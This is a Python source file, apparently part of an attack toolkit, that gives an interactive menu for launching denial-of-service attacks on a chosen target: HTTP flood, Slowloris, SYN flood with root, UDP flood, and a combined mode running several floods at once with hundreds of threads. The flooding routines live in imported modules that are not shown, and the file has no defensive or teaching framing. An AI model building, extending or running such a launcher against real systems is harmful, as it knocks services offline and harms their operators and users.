import threading, time
from core.colors import Colors
from modules import dos_http, dos_slow, dos_syn, dos_udp

def _ask(p, d=""):
    try: v = input(Colors.prompt(f"{p} [{d}]> " if d != "" else f"{p}> ")).strip()
    except (KeyboardInterrupt, EOFError): print(); return ""
    return v or str(d)

def run(engine, target):
    while True:
        print()
        Colors.header("--- DoS vectors ---")
        print("[1] HTTP flood  [2] Slowloris  [3] SYN (root)  [4] UDP  [5] Full stack  [0] Back")
        c = _ask("select", "0")
        if c == "0": return
        try:
            if c == "1":
                th = int(_ask("threads", 200) or 200)
                mod = dos_http.DOSHTTP(engine, target, threads=th, vector="get"); mod.run()
            elif c == "2":
                th = int(_ask("threads", 200) or 200)
                mod = dos_slow.DOSSlow(engine, target, threads=th, vector="slowloris"); mod.run()
            elif c == "3":
                if not engine.cfg: pass
                from core import cleanup
                if not cleanup.require_root("3-syn"): continue
                mod = dos_syn.DOSSyn(engine, target, threads=50, port=80); mod.run()
            elif c == "4":
                mod = dos_udp.DOSUDP(engine, target, threads=200, port=80); mod.run()
            elif c == "5":
                t1 = threading.Thread(target=dos_http.DOSHTTP(engine, target, threads=100).run, daemon=True); t1.start()
                t2 = threading.Thread(target=dos_slow.DOSSlow(engine, target, threads=100).run, daemon=True); t2.start()
                time.sleep(30)
            else:
                Colors.warn(f"bad choice {c!r}")
        except KeyboardInterrupt:
            Colors.info("interrupted")
